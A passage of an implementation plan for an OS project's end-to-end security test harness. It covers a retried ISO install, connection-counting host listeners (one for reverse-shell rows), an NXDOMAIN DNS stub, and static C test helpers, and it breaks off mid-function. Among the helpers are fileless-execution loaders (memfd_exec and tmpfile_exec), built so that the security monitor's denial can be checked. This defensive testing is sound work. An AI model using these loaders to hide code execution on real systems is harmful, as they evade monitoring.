s4-v2 4.1: "a fresh unattended install from the newest ISO (the base suite's installer path)". test_01's body becomes `install_from_iso`, which the gauntlet's fixture calls too. Flake hardening (binding amendment 4): QEMU user networking has failed to resolve the mirrors (`build/s5-staging/s2-e2e.log`: `error: no network: https://geo.mirror.pkgbuild.com is unreachable`, after 12 s). An install that failed at a step that downloads — step 1's mirror check, step 9's pacstrap — starts over on a fresh disk, at most 3 attempts; any other failure fails at once, and a timeout (`SerialTimeout`) is never retried. Each failed attempt's transcript is kept as `serial-attempt<N>.log` (`Vm.prepare` would delete it).

- [ ] **Step 1: Write the failing tests**

In `tests/e2e/test_harness_unit.py`, extend the `from .test_e2e import (…)` list with `install_from_iso` and `is_network_failure` (alphabetical), and append after `test_the_install_wait_returns_on_progress_and_the_next_wait_sees_a_later_error`:

```python
def test_only_a_failure_at_a_step_that_downloads_is_retried() -> None:
    tail = " (while waiting for 'gen-0001 built'); last output:\n..."
    for line in (
        "aios-install: error: no network: https://geo.mirror.pkgbuild.com is unreachable (Wi-Fi: iwctl)",
        "aios-install: error: no CachyOS mirror answered (tried the first 3 https Servers in /etc/x)",
        "aios-install: error: the package mirrors are unreachable",
        "aios-install: step 9 (bootstrap) failed (exit 1)",
    ):
        assert is_network_failure(line + tail), line
    for line in (
        "aios-install: step 3 (partition) failed (exit 1)",
        "aios-install: error: /dev/vda is 10 GiB; AIOS needs at least 20 GiB",
        "aios-install: step 10 (bootloader) failed (exit 1)",
    ):
        assert not is_network_failure(line + tail), line


# QEMU for the install: the ISO's boot menu, then a first install that fails at the mirror
# check and a second that completes; a boot from the disk shows the LUKS prompt.
FAKE_QEMU_FLAKY = """
import json, os, socket, sys
argv = sys.argv
chardevs = [argv[i + 1] for i, a in enumerate(argv) if a == "-chardev"]
def path(name):
    spec = next(c for c in chardevs if f"id={name}," in c)
    return dict(kv.split("=", 1) for kv in spec.split(",")[1:])["path"]
workdir = os.path.dirname(path("serial0"))
with open(os.path.join(workdir, "qemu-starts.jsonl"), "a") as f:
    f.write(json.dumps(argv) + "\\n")
tpm = socket.socket(socket.AF_UNIX)
tpm.connect(path("chrtpm"))
server = socket.socket(socket.AF_UNIX)
server.bind(path("serial0"))
server.listen(1)
conn, _ = server.accept()
if "-no-reboot" not in argv:
    conn.sendall(b"Please enter passphrase for disk aios: ")
    conn.recv(1)
    sys.exit(0)
counter = os.path.join(workdir, "installs")
n = int(open(counter).read()) + 1 if os.path.exists(counter) else 1
open(counter, "w").write(str(n))
conn.sendall(b"AIOS install medium (x86_64, UEFI, serial console)\\r\\n")
while b"\\r" not in conn.recv(64):
    pass
conn.sendall(b"aios-install: step 1/13: preflight\\r\\n")
if n == 1:
    conn.sendall(b"aios-install: error: no network: https://geo.mirror.pkgbuild.com is unreachable (Wi-Fi: iwctl)\\r\\n")
    conn.recv(1)  # until the harness powers it off
    sys.exit(0)
conn.sendall(
    b"gen-0001 built in /mnt/aios-top\\r\\naios-install: installation complete\\r\\n"
    b"aios-install: rebooting into AIOS\\r\\n"
)
"""


def test_an_install_that_failed_at_the_mirror_check_starts_over_on_a_fresh_disk(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    for name, text in (("qemu", FAKE_QEMU_FLAKY), ("swtpm", FAKE_SWTPM)):
        (bin_dir / name).write_text(f"#!{sys.executable}\n{text}")
        (bin_dir / name).chmod(0o755)
    (bin_dir / "qemu-img").write_text('#!/bin/sh\n: > "$5"\n')
    (bin_dir / "qemu-img").chmod(0o755)
    monkeypatch.setenv("PATH", f"{bin_dir}:{os.environ['PATH']}")
    (tmp_path / "VARS.fd").write_bytes(b"vars")
    cfg = VmConfig(
        workdir=tmp_path / "vm",
        iso=tmp_path / "aios.iso",
        ovmf_code=tmp_path / "CODE.fd",
        ovmf_vars=tmp_path / "VARS.fd",
        qemu=str(bin_dir / "qemu"),
        swtpm=str(bin_dir / "swtpm"),
    )
    vm = Vm(cfg)
    vm.prepare(E2E_INSTALL)
    machine = Machine(vm)

    with vm:
        vm.start(install=True)
        install_from_iso(machine)
        machine.serial.expect(r"Please enter passphrase", 5)

    starts = [json.loads(line) for line in (cfg.workdir / "qemu-starts.jsonl").read_text().splitlines()]
    assert starts == [qemu_argv(cfg, install=True)] * 2 + [qemu_argv(cfg, install=False)]
    assert "no network" in (cfg.workdir / "serial-attempt1.log").read_text()
    assert "installation complete" in cfg.transcript.read_text()
```

- [ ] **Step 2: Run them and see them fail**

Run: `$PYTEST -p no:cacheprovider -q tests/e2e/test_harness_unit.py`
Expected: collection fails with `ImportError: cannot import name 'install_from_iso' from 'e2e.test_e2e'`.

- [ ] **Step 3: Extract and harden the install**

In `tests/e2e/test_e2e.py`, change `from .serial import Serial, Shell, choose_boot_entry, expect_unless, login_root_shell, unlock_luks` to

```python
from .serial import (
    Serial,
    SerialFailure,
    Shell,
    choose_boot_entry,
    expect_unless,
    login_root_shell,
    unlock_luks,
)
```

After the `INSTALL_FAILURE = …` line, add:

```python
# The install's failures at a step that downloads: the preflight's mirror check
# (installer/lib/network.sh) and the bootstrap's pacstrap. QEMU's user networking has failed
# to resolve the mirrors (S5 §4.1); these, and only these, start over on a fresh disk.
NETWORK_FAILURE = re.compile(
    r"aios-install: (?:error: (?:no network: |no CachyOS mirror answered|the package mirrors are unreachable)"
    r"|step (?:1|9) \((?:preflight|bootstrap)\) failed)"
)
INSTALL_ATTEMPTS = 3
```

After `expect_install`, add:

```python
def is_network_failure(message: str) -> bool:
    """Whether a SerialFailure from expect_install (its message starts with the installer's
    failure line) is a step that downloads."""
    return NETWORK_FAILURE.match(message) is not None


def run_install(serial: Serial) -> None:
    """The ISO's serial boot entry, then aios-install from the fw_cfg config, up to its
    reboot."""
    choose_boot_entry(serial, ISO_SERIAL_TITLE, ISO_SERIAL_KEY, BOOT_TIMEOUT)
    expect_install(serial, r"aios-install: step 1/13: preflight", BOOT_TIMEOUT)
    expect_install(serial, r"gen-0001 built in /mnt/aios-top", INSTALL_TIMEOUT)
    expect_install(serial, r"aios-install: installation complete", 10 * 60)
    expect_install(serial, r"aios-install: rebooting into AIOS", 60)


def install_from_iso(machine: Machine, attempts: int = INSTALL_ATTEMPTS) -> None:
    """Install the ISO unattended (the VM was started with install=True), then power on from
    the disk. An install that failed at a step that downloads starts over on a fresh disk —
    the preflight changed nothing, and prepare() wipes what a failed bootstrap left — at
    most `attempts` times in all; its transcript is kept as serial-attempt<N>.log. Any other
    failure, and any timeout, fails at once (S5 §4.1)."""
    cfg = machine.vm.cfg
    for attempt in range(1, attempts + 1):
        try:
            run_install(machine.serial)
            break
        except SerialFailure as err:
            if attempt == attempts or not is_network_failure(str(err)):
                raise
            print(f"install attempt {attempt} failed at a network step; starting over: {str(err).splitlines()[0]}")
            machine.vm.stop()
            if cfg.transcript.exists():
                cfg.transcript.rename(cfg.workdir / f"serial-attempt{attempt}.log")
            machine.vm.prepare(E2E_INSTALL)
            machine.vm.start(install=True)
    machine.restart_from_disk()
```

Replace `test_01_unattended_install_from_the_iso` with:

```python
def test_01_unattended_install_from_the_iso(machine: Machine) -> None:
    """The serial boot entry, then aios-install from the fw_cfg config, then the reboot,
    which powers the VM on again from the disk alone. An install that failed at a step that
    downloads starts over (install_from_iso)."""
    install_from_iso(machine)
```

- [ ] **Step 4: Run the harness tests**

Run: `$PYTEST -p no:cacheprovider -q tests/e2e/test_harness_unit.py`
Expected: `45 passed` (the flaky-install test takes about 3 s: two boot-menu waits).

- [ ] **Step 5: Commit**

```bash
make check
git add tests/e2e/test_e2e.py tests/e2e/test_harness_unit.py
git commit -F - <<'MSG'
test(e2e): one install for both suites, started over only on a network step (S5 §4.1)

test_01's install becomes install_from_iso, which the gauntlet's fixture calls
too. QEMU's user networking has failed to resolve the mirrors: a failure at the
preflight's mirror check or the bootstrap starts over on a fresh disk, at most
three attempts, each transcript kept. Nothing else is retried.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---

## Task 6: Host side — accept-counting listeners and the NXDOMAIN stub

**Files:**
- Create: `tests/e2e/hostnet.py`
- Modify: `tests/e2e/test_gauntlet_unit.py` (imports; new section)

s4-v2 4.1: "TCP listeners that count accepted connections; a stub DNS server on a free host port (never 5353) answering NXDOMAIN". The council's false pass was "beacon connects counted on attempt": a connection counts once the host accepted it. The reverse shells need a listener that keeps its connections open. The SysRq and shutdown probes each get a listener of their own, so their positive controls and their refused connects are counted apart from the beacon's.

- [ ] **Step 1: Write the failing tests**

In `tests/e2e/test_gauntlet_unit.py`, replace the imports with:

```python
from __future__ import annotations

import json
import socket
import struct
import textwrap
import time
from pathlib import Path
from typing import Callable

import pytest

from .hostnet import AcceptCounter, DnsStub, HostNet, nxdomain_reply, parse_question

HERE = Path(__file__).resolve().parent


def wait_for(check: Callable[[], bool], timeout: float = 5.0) -> None:
    deadline = time.monotonic() + timeout
    while not check():
        assert time.monotonic() < deadline, "timed out"
        time.sleep(0.02)
```

and append:

```python
# --- hostnet.py --------------------------------------------------------------------------


def dns_query(name: str, qid: int = 0x1234, edns: bool = True) -> bytes:
    """A recursive A query, with an EDNS0 OPT record as resolved sends one."""
    header = struct.pack("!HHHHHH", qid, 0x0100, 1, 0, 0, 1 if edns else 0)
    qname = b"".join(bytes([len(label)]) + label.encode() for label in name.split(".")) + b"\x00"
    opt = b"\x00" + struct.pack("!HHIH", 41, 1232, 0, 0) if edns else b""
    return header + qname + struct.pack("!HH", 1, 1) + opt


def test_an_accept_counter_counts_the_connections_it_accepted_and_closes_them() -> None:
    counter = AcceptCounter()
    try:
        for _ in range(3):
            with socket.create_connection(("127.0.0.1", counter.port), timeout=5) as conn:
                assert conn.recv(1) == b""  # closed by the counter
        wait_for(lambda: counter.accepted == 3)
    finally:
        counter.close()


def test_a_holding_counter_keeps_its_connections_open_until_it_closes() -> None:
    counter = AcceptCounter(hold=True)
    conn = socket.create_connection(("127.0.0.1", counter.port), timeout=5)
    wait_for(lambda: counter.accepted == 1)
    conn.settimeout(0.3)
    with pytest.raises(TimeoutError):
        conn.recv(1)  # held: no data, no EOF

    counter.close()

    conn.settimeout(5)
    assert conn.recv(1) == b""
    conn.close()


def test_a_question_is_answered_nxdomain_with_its_id_question_and_edns() -> None:
    query = dns_query("AbC.g212-ab12cd34.test")

    name, end = parse_question(query)
    reply = nxdomain_reply(query)

    assert name == "abc.g212-ab12cd34.test"
    qid, flags, qd, an, ns, ar = struct.unpack("!HHHHHH", reply[:12])
    assert (qid, qd, an, ns, ar) == (0x1234, 1, 0, 0, 1)
    assert flags & 0x8000 and flags & 0x0100 and flags & 0x000F == 3  # QR, RD echoed, NXDOMAIN
    assert reply[12:end] == query[12:end]
    # The OPT record echoed: resolved keeps EDNS0 instead of retrying without it.
    assert reply[end:] == b"\x00" + struct.pack("!HHIH", 41, 1232, 0, 0)


def test_a_query_without_edns_gets_no_opt_and_garbage_gets_no_answer() -> None:
    query = dns_query("x.test", edns=False)
    reply = nxdomain_reply(query)

    assert struct.unpack("!H", reply[10:12])[0] == 0 and len(reply) == len(query)
    assert parse_question(b"\x00" * 5) is None
    assert nxdomain_reply(query[:14]) is None  # the name is cut off
    assert nxdomain_reply(query[:2] + b"\x81" + query[3:]) is None  # a response, not a query
    assert parse_question(query[:12] + b"\xc0\x0c" + query[-4:]) is None  # no pointers in a question


def test_the_dns_stub_answers_and_records_every_name() -> None:
    stub = DnsStub()
    client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    client.settimeout(5)
    try:
        for i in range(3):
            client.sendto(dns_query(f"l{i}.g212-ab12cd34.test"), ("127.0.0.1", stub.port))
            reply, _ = client.recvfrom(4096)
            assert reply[3] & 0x0F == 3
        client.sendto(dns_query("other.example"), ("127.0.0.1", stub.port))
        client.recvfrom(4096)

        assert stub.count_under("g212-ab12cd34.test") == 3
        assert stub.names[-1] == "other.example"
    finally:
        client.close()
        stub.close()


def test_the_dns_stub_never_takes_the_mdns_port() -> None:
    # s4-v2 4.1: the host's UDP 5353 belongs to mDNS; the row hands resolvectl the stub's port.
    stubs = [DnsStub() for _ in range(3)]
    try:
        assert all(s.port not in (0, 5353) for s in stubs)
        assert len({s.port for s in stubs}) == 3
    finally:
        for s in stubs:
            s.close()


def test_host_net_opens_every_listener_and_closes_them_all() -> None:
    net = HostNet()
    ports = (net.beacon.port, net.probe.port, net.shutdown.port, net.shells.port)

    assert len(set(ports)) == 4 and net.dns.port not in (0, 5353)
    assert net.shells.hold and not any(c.hold for c in (net.beacon, net.probe, net.shutdown))
    net.close()
    for port in ports:
        with pytest.raises(ConnectionRefusedError):
            socket.create_connection(("127.0.0.1", port), timeout=5)
```

- [ ] **Step 2: Run them and see them fail**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: collection fails with `ModuleNotFoundError: No module named 'e2e.hostnet'`.

- [ ] **Step 3: Implement**

Create `tests/e2e/hostnet.py`:

```python
"""The host side of the gauntlet (S5 §4.1): what the VM reaches at 10.0.2.2, which QEMU user
networking maps to the host's 127.0.0.1.

AcceptCounter counts the TCP connections it accepts: a connection counts once the host
accepted it, never on the guest's attempt (the council's false pass). With hold=True it
keeps them open, for the reverse shells; otherwise it closes each at once, for the beacon
and the lockdown probes. DnsStub answers every query NXDOMAIN on a free port — never 5353,
which a desktop host's mDNS responder holds — and records the names asked.
"""

from __future__ import annotations

import socket
import struct
import threading

OPT = 41  # EDNS0's pseudo record type


class AcceptCounter:
    """A TCP listener on host:<free port> that counts the connections it accepts."""

    def __init__(self, hold: bool = False, host: str = "127.0.0.1"):
        self.hold = hold
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._sock.bind((host, 0))
        self._sock.listen(16)
        self._sock.settimeout(0.2)
        self.port: int = self._sock.getsockname()[1]
        self._lock = threading.Lock()
        self._accepted = 0
        self._held: list[socket.socket] = []
        self._stop = threading.Event()
        self._thread = threading.Thread(target=self._serve, daemon=True)
        self._thread.start()

    @property
    def accepted(self) -> int:
        with self._lock:
            return self._accepted

    def _serve(self) -> None:
        while not self._stop.is_set():
            try:
                conn, _ = self._sock.accept()
            except TimeoutError:
                continue
            except OSError:
                return
            with self._lock:
                self._accepted += 1
                if self.hold:
                    self._held.append(conn)
                    continue
            conn.close()

    def close(self) -> None:
        self._stop.set()
        self._thread.join(timeout=5)
        self._sock.close()
        with self._lock:
            for conn in self._held:
                conn.close()
            self._held.clear()


def parse_question(packet: bytes) -> tuple[str, int] | None:
    """The first question's name (lowercase, no trailing dot) and the offset just past its
    QTYPE and QCLASS; None for anything that is not a well-formed query question."""
    if len(packet) < 12 or struct.unpack("!H", packet[4:6])[0] < 1:
        return None
    labels: list[str] = []
    i = 12
    while True:
        if i >= len(packet):
            return None
        n = packet[i]
        if n == 0:
            i += 1
            break
        if n & 0xC0 or i + 1 + n > len(packet):
            return None  # compression pointers have no place in a question
        labels.append(packet[i + 1 : i + 1 + n].decode("ascii", "replace").lower())
        i += 1 + n
    if i + 4 > len(packet):
        return None
    return ".".join(labels), i + 4


def _has_opt(query: bytes, end: int) -> bool:
    """Whether the record after a lone question is EDNS0's OPT (root name, type 41)."""
    an, ns, ar = struct.unpack("!HHH", query[6:12])
    return (
        an == 0
        and ns == 0
        and ar >= 1
        and len(query) >= end + 3
        and query[end] == 0
        and struct.unpack("!H", query[end + 1 : end + 3])[0] == OPT
    )


def nxdomain_reply(query: bytes) -> bytes | None:
    """The NXDOMAIN answer to `query`: the same id, opcode and RD, the question echoed, and an
    empty OPT record when the query had one (so resolved keeps EDNS0 rather than retrying
    without it). None for a response or a malformed packet."""
    parsed = parse_question(query)
    if parsed is None:
        return None
    _, end = parsed
    qid, flags = struct.unpack("!HH", query[:4])
    if flags & 0x8000:
        return None
    reply_flags = 0x8000 | (flags & 0x7800) | (flags & 0x0100) | 0x0080 | 3  # QR, opcode, RD, RA, NXDOMAIN
    opt = b"\x00" + struct.pack("!HHIH", OPT, 1232, 0, 0) if _has_opt(query, end) else b""
    header = struct.pack("!HHHHHH", qid, reply_flags, 1, 0, 0, 1 if opt else 0)
    return header + query[12:end] + opt


class DnsStub:
    """A UDP DNS server on host:<free port> that answers NXDOMAIN and records every name
    asked. Never 5353 (s4-v2 4.1): the DNS row gives resolvectl `port`."""

    def __init__(self, host: str = "127.0.0.1"):
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self._sock.bind((host, 0))
        if self._sock.getsockname()[1] == 5353:  # the kernel's choice, not ours: take another
            spare = self._sock
            self._sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            self._sock.bind((host, 0))
            spare.close()
        self._sock.settimeout(0.2)
        self.port: int = self._sock.getsockname()[1]
        self._lock = threading.Lock()
        self._names: list[str] = []
        self._stop = threading.Event()
        self._thread = threading.Thread(target=self._serve, daemon=True)
        self._thread.start()

    @property
    def names(self) -> list[str]:
        with self._lock:
            return list(self._names)

    def count_under(self, domain: str) -> int:
        """How many queries asked for `domain` or a name under it."""
        domain = domain.lower().rstrip(".")
        return sum(1 for n in self.names if n == domain or n.endswith("." + domain))

    def _serve(self) -> None:
        while not self._stop.is_set():
            try:
                data, peer = self._sock.recvfrom(4096)
            except TimeoutError:
                continue
            except OSError:
                return
            question = parse_question(data)
            if question is not None:
                with self._lock:
                    self._names.append(question[0])
            reply = nxdomain_reply(data)
            if reply is not None:
                self._sock.sendto(reply, peer)

    def close(self) -> None:
        self._stop.set()
        self._thread.join(timeout=5)
        self._sock.close()


class HostNet:
    """Every host listener the gauntlet uses, opened for the module and closed after it: the
    beacon's counter, the SysRq and shutdown probes' counters, the reverse shells' holding
    listener, the DNS stub."""

    def __init__(self) -> None:
        self.beacon = AcceptCounter()
        self.probe = AcceptCounter()
        self.shutdown = AcceptCounter()
        self.shells = AcceptCounter(hold=True)
        self.dns = DnsStub()

    def close(self) -> None:
        for part in (self.beacon, self.probe, self.shutdown, self.shells, self.dns):
            part.close()
```

- [ ] **Step 4: Run them and see them pass**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: `10 passed`.

- [ ] **Step 5: Commit**

```bash
make check
git add tests/e2e/hostnet.py tests/e2e/test_gauntlet_unit.py
git commit -F - <<'MSG'
test(e2e): accept-counting listeners and an NXDOMAIN DNS stub for the gauntlet (S5 §4.1)

A connection counts once the host accepted it, never on the guest's attempt.
The stub binds a free port, never the host mDNS responder's 5353. The SysRq and
shutdown probes get listeners of their own.

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>
Claude-Session: https://claude.ai/code/session_017tTdANxhvEAWe4ixpoG1P2
MSG
```

---
## Task 7: The helper protocol and the exec loaders — compiled statically on the host

**Files:**
- Create: `tests/e2e/assets.py` (compile part)
- Create: `tests/e2e/gauntlet/src/gauntlet.h`, `marker.c`, `try_exec.c`, `memfd_exec.c`, `tmpfile_exec.c`
- Modify: `tests/e2e/test_gauntlet_unit.py` (imports; new section)

s4-v2 4.1: "static C helpers built on the host" (the installed system has no compiler; static, so the guest's glibc need not match the host's). s4-v2 4.2: "A denied row asserts the helper's errno and that its success marker never printed; a would-deny row asserts the marker printed", and alerts match "by rule id and the row's pid or argv token". One protocol for every helper: `GAUNTLET pid=<pid> token=<token>` first (flushed before any exec, which keeps the pid), `GAUNTLET-OK <token>` on success, `GAUNTLET-ERR <step> errno=<n>` and exit 3 on a refused step, usage on stderr and exit 2. On the host (no Sentinel) every exec goes through, which proves the loaders work.

- [ ] **Step 1: Write the failing tests**

In `tests/e2e/test_gauntlet_unit.py`, add `import os`, `import re` and `import subprocess` to the plain imports (alphabetical), add after the `hostnet` import:

```python
from .assets import compile_helper, helper_names, is_static_elf
```

and append:

```python
# --- the C helpers (gauntlet/src) --------------------------------------------------------


@pytest.fixture(scope="module")
def built(tmp_path_factory: pytest.TempPathFactory) -> Path:
    """Every helper in gauntlet/src, compiled once for the module."""
    out = tmp_path_factory.mktemp("bin")
    for name in helper_names():
        compile_helper(name, out)
    return out


def run_helper(path: Path, *args: str, timeout: float = 30) -> subprocess.CompletedProcess[str]:
    return subprocess.run([str(path), *args], capture_output=True, text=True, timeout=timeout)


def last_line(proc: subprocess.CompletedProcess[str]) -> str:
    return proc.stdout.splitlines()[-1]


def test_every_helper_compiles_to_a_static_executable(built: Path) -> None:
    assert {"marker", "try_exec", "memfd_exec", "tmpfile_exec"} <= set(helper_names())
    for name in helper_names():
        exe = built / name
        assert os.access(exe, os.X_OK), name
        assert is_static_elf(exe), f"{name} is dynamically linked"


def test_is_static_elf_tells_a_static_binary_from_a_dynamic_one(built: Path, tmp_path: Path) -> None:
    assert is_static_elf(built / "marker")
    assert not is_static_elf(Path("/usr/bin/true"))  # dynamically linked on the host
    script = tmp_path / "script"
    script.write_text("#!/bin/sh\n")
    assert not is_static_elf(script)


def test_the_marker_announces_its_pid_then_its_success(built: Path) -> None:
    proc = run_helper(built / "marker", "g203-00000000")

    assert proc.returncode == 0
    first, second = proc.stdout.splitlines()
    assert re.fullmatch(r"GAUNTLET pid=\d+ token=g203-00000000", first)
    assert second == "GAUNTLET-OK g203-00000000"


def test_try_exec_becomes_its_target_and_keeps_the_pid(built: Path) -> None:
    proc = run_helper(built / "try_exec", str(built / "marker"), "g203-00000000")

    assert proc.returncode == 0
    pids = re.findall(r"^GAUNTLET pid=(\d+) token=g203-00000000$", proc.stdout, re.M)
    assert len(pids) == 2 and pids[0] == pids[1]  # the pid a row matches on survives the exec
    assert last_line(proc) == "GAUNTLET-OK g203-00000000"


def test_a_failed_exec_is_reported_with_its_errno_and_exit_3(built: Path, tmp_path: Path) -> None:
    proc = run_helper(built / "try_exec", str(tmp_path / "missing"), "g202-00000000")
    assert (proc.returncode, last_line(proc)) == (3, "GAUNTLET-ERR exec errno=2")

    plain = tmp_path / "plain"
    plain.write_text("data")
    plain.chmod(0o644)
    proc = run_helper(built / "try_exec", str(plain), "g202-00000000")
    assert (proc.returncode, last_line(proc)) == (3, "GAUNTLET-ERR exec errno=13")


def test_a_helper_called_wrongly_prints_its_usage_and_exits_2(built: Path) -> None:
    proc = run_helper(built / "marker")

    assert proc.returncode == 2 and proc.stderr.startswith("usage: marker TOKEN")


def test_memfd_exec_runs_its_source_from_a_memfd(built: Path) -> None:
    proc = run_helper(built / "memfd_exec", str(built / "marker"), "g201-00000000")

    assert proc.returncode == 0, proc.stdout + proc.stderr
    pids = re.findall(r"^GAUNTLET pid=(\d+) ", proc.stdout, re.M)
    assert len(pids) == 2 and pids[0] == pids[1]
    assert last_line(proc) == "GAUNTLET-OK g201-00000000"


def test_memfd_exec_reports_a_missing_source(built: Path, tmp_path: Path) -> None:
    proc = run_helper(built / "memfd_exec", str(tmp_path / "none"), "g201-00000000")

    assert (proc.returncode, last_line(proc)) == (3, "GAUNTLET-ERR open errno=2")


def test_tmpfile_exec_runs_an_unlinked_copy(built: Path, tmp_path: Path) -> None:
    proc = run_helper(built / "tmpfile_exec", str(tmp_path), str(built / "marker"), "g205-00000000")

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert last_line(proc) == "GAUNTLET-OK g205-00000000"
    assert not any(tmp_path.iterdir())  # O_TMPFILE: nothing was ever linked into the directory


def test_tmpfile_exec_reports_a_missing_directory(built: Path, tmp_path: Path) -> None:
    proc = run_helper(built / "tmpfile_exec", str(tmp_path / "none"), str(built / "marker"), "g205-00000000")

    assert (proc.returncode, last_line(proc)) == (3, "GAUNTLET-ERR o_tmpfile errno=2")
```

- [ ] **Step 2: Run them and see them fail**

Run: `$PYTEST -p no:cacheprovider -p pytester -q tests/e2e/test_gauntlet_unit.py`
Expected: collection fails with `ModuleNotFoundError: No module named 'e2e.assets'`.

- [ ] **Step 3: The header, the four helpers, the compile step**

Create `tests/e2e/gauntlet/src/gauntlet.h`:

```c
/* Shared by the gauntlet's guest helpers (S5 §4.2). Each helper is a static binary built on
 * the host (tests/e2e/assets.py) and run from the read-only CD-ROM at /run/gauntlet/bin.
 * It prints, one line each and flushed before anything can exec or exit:
 *   GAUNTLET pid=<pid> token=<token>     first, so the harness can match the alert by pid
 *   GAUNTLET-OK <token>                  the step the row is about went through
 *   GAUNTLET-ERR <step> errno=<n>        a step was refused; the helper exits 3
 * and a usage line on stderr with exit 2 when it is called wrongly. The harness parses
 * them with rows.parse_helper. */
#ifndef GAUNTLET_H
#define GAUNTLET_H

#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#define GAUNTLET_REFUSED 3

static inline void announce(const char *token)
{
	printf("GAUNTLET pid=%d token=%s\n", (int)getpid(), token);
	fflush(stdout);
}

static inline void ok(const char *token)
{
	printf("GAUNTLET-OK %s\n", token);
	fflush(stdout);
}

static inline __attribute__((noreturn)) void fail(const char *step)
{
	int e = errno;

	printf("GAUNTLET-ERR %s errno=%d\n", step, e);
	fflush(stdout);
	exit(GAUNTLET_REFUSED);
}

static inline __attribute__((noreturn)) void usage(const char *text)
{
	fprintf(stderr, "usage: %s\n", text);
	exit(2);
}

/* Copy everything readable from `from` to `to`. */
static inline void copy_fd(int from, int to)
{
	char buf[65536];
	ssize_t n;

	while ((n = read(from, buf, sizeof(buf))) > 0)
		if (write(to, buf, (size_t)n) != n)
			fail("write");
	if (n < 0)
		fail("read");
}

#endif
```

Create `tests/e2e/gauntlet/src/marker.c`:

```c
/* marker TOKEN: the program the exec rows try to run. Its GAUNTLET-OK is the proof that an
 * exec happened; a denied row asserts it never printed (S5 §4.2). */
#include "gauntlet.h"

int main(int argc, char **argv)
{
	if (argc != 2)
		usage("marker TOKEN");
	announce(argv[1]);
	ok(argv[1]);
	return 0;
}
```

Create `tests/e2e/gauntlet/src/try_exec.c`:

```c
/* try_exec PATH TOKEN: become PATH (with TOKEN as its one argument), so the exec keeps the
 * pid announced first. A refused exec is GAUNTLET-ERR exec: the /dev/shm, /tmp, /var/tmp,
 * nested-subvolume and PrivateTmp rows. */
#include "gauntlet.h"

int main(int argc, char **argv)
{
	char *args[3];

	if (argc != 3)
		usage("try_exec PATH TOKEN");
	announce(argv[2]);
	args[0] = argv[1];
	args[1] = argv[2];
	args[2] = NULL;
	execv(argv[1], args);
	fail("exec");
}
```

Create `tests/e2e/gauntlet/src/memfd_exec.c`:

```c
/* memfd_exec SRC TOKEN: copy SRC into a memfd and fexecve it, the fileless loader of the
 * exec-memfd row (core spec §14). */
#define _GNU_SOURCE
#include <fcntl.h>
#include <sys/mman.h>
#include "gauntlet.h"

#ifndef MFD_EXEC
#define MFD_EXEC 0x0010U
#endif

int main(int argc, char **argv)
{
	char *args[3];
	char *envp[] = { NULL };
	int src, fd;

	if (argc != 3)
		usage("memfd_exec SRC TOKEN");
	announce(argv[2]);
	src = open(argv[1], O_RDONLY | O_CLOEXEC);
	if (src < 0)
		fail("open");
	fd = memfd_create("gauntlet", MFD_CLOEXEC | MFD_EXEC);
	if (fd < 0 && errno == EINVAL) /* a kernel before MFD_EXEC */
		fd = memfd_create("gauntlet", MFD_CLOEXEC);
	if (fd < 0)
		fail("memfd_create");
	copy_fd(src, fd);
	args[0] = "memfd";
	args[1] = argv[2];
	args[2] = NULL;
	fexecve(fd, args, envp);
	fail("exec");
}
```

Create `tests/e2e/gauntlet/src/tmpfile_exec.c`:

```c
/* tmpfile_exec DIR SRC TOKEN: copy SRC into an unlinked O_TMPFILE in DIR and exec it, the
 * exec-deleted row (core spec §14). The writable fd is swapped for a read-only one through
 * /proc/self/fd first: exec refuses a file that is open for writing (ETXTBSY). */
#define _GNU_SOURCE
#include <fcntl.h>
#include "gauntlet.h"

int main(int argc, char **argv)
{
	char path[64];
	char *args[3];
	char *envp[] = { NULL };
	int src, w, r;

	if (argc != 4)
		usage("tmpfile_exec DIR SRC TOKEN");
	announce(argv[3]);
	src = open(argv[2], O_RDONLY | O_CLOEXEC);
	if (src < 0)
		fail("open");
	w = open(argv[1], O_TMPFILE | O_RDWR | O_CLOEXEC, 0700);
	if (w < 0)
		fail("o_tmpfile");
	copy_fd(src, w);
	snprintf(path, sizeof(path), "/proc/self/fd/%d", w);
	r = open(path, O_RDONLY | O_CLOEXEC);
	if (r < 0)
		fail("reopen");
	close(w);
	args[0] = "deleted";
	args[1] = argv[3];
	args[2] = NULL;
	fexecve(r, args, envp);
	fail("exec");
}
```

Create `tests/e2e/assets.py`:

```python
"""The gauntlet's static helpers (S5 §4.1): C programs in gauntlet/src, compiled on the host
— the installed system has no compiler — and linked statically, so the guest's glibc need
not match the host's."""

from __future__ import annotations

import subprocess
from pathlib import Path

GAUNTLET_DIR = Path(__file__).resolve().parent / "gauntlet"
SRC_DIR = GAUNTLET_DIR / "src"
DRIVERS_DIR = GAUNTLET_DIR / "drivers"
CFLAGS = ("-static", "-O2", "-std=gnu11", "-Wall", "-Wextra", "-Werror")
PT_INTERP = 3


def helper_names() -> list[str]:
    """Every helper: one per gauntlet/src/<name>.c."""
    return sorted(p.stem for p in SRC_DIR.glob("*.c"))


def compile_helper(name: str, out_dir: Path, cc: str = "cc") -> Path:
    out = out_dir / name
    subprocess.run([cc, *CFLAGS, "-I", str(SRC_DIR), "-o", str(out), str(SRC_DIR / f"{name}.c")], check=True)
    return out


def is_static_elf(path: Path) -> bool:
    """A 64-bit little-endian ELF executable with program headers and no PT_INTERP: it needs
    no dynamic loader."""
    data = path.read_bytes()
    if len(data) < 64 or data[:4] != b"\x7fELF" or data[4] != 2 or data[5] != 1:
        return False
    phoff = int.from_bytes(data[32:40], "little")
    phentsize = int.from_bytes(data[54:56], "little")
